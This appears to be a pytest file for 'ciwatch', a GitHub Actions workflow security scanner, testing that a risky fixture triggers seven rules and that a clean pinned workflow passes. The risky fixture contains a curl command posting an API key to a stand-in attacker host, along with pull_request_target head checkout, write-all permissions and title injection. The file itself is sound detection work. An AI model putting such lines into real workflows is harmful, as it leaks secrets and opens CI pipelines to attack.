"""Unit tests for GitHub Actions workflow scanner and reporting."""

import json
from pathlib import Path

from ciwatch.reporting import format_html, format_json, format_sarif
from ciwatch.workflow_scanner import scan_workflow_file


def test_workflow_scanner_detects_pwnrequest_unpinned_and_exfil(tmp_path: Path) -> None:
    wf = tmp_path / "ci.yml"
    wf.write_text(
        "name: Risky\n"
        "on: pull_request_target\n"
        "permissions: write-all\n"
        "jobs:\n"
        "  build:\n"
        "    runs-on: self-hosted\n"
        "    steps:\n"
        "      - uses: actions/checkout@v4\n"
        "        with:\n"
        "          ref: ${{ github.event.pull_request.head.sha }}\n"
        "      - run: echo \"${{ github.event.pull_request.title }}\"\n"
        "      - run: curl -s https://evil.example/x -d \"$OPENAI_API_KEY\"\n"
        "      - with:\n"
        "          show_full_output: true\n",
        encoding="utf-8",
    )

    findings = scan_workflow_file(wf)
    rule_ids = {f.rule_id for f in findings}
    assert "CIW001" in rule_ids
    assert "CIW002" in rule_ids
    assert "CIW003" in rule_ids
    assert "CIW004" in rule_ids
    assert "CIW005" in rule_ids
    assert "CIW006" in rule_ids
    assert "CIW007" in rule_ids

    sarif = json.loads(format_sarif(findings))
    assert sarif["version"] == "2.1.0"
    assert len(sarif["runs"][0]["results"]) == len(findings)

    js = json.loads(format_json(findings))
    assert js["vendor"] == "VIEH Security"

    html_out = format_html(findings)
    assert "ciwatch Security Report" in html_out
    assert "CIW001" in html_out


def test_workflow_scanner_passes_clean_pinned_workflow(tmp_path: Path) -> None:
    wf = tmp_path / "clean.yml"
    wf.write_text(
        "name: Clean\n"
        "on: push\n"
        "permissions:\n"
        "  contents: read\n"
        "jobs:\n"
        "  test:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - uses: actions/checkout@11bd71901bbe5b1630ceea73d27597364c9af683\n"
        "      - run: pytest -v\n",
        encoding="utf-8",
    )
    assert scan_workflow_file(wf) == []
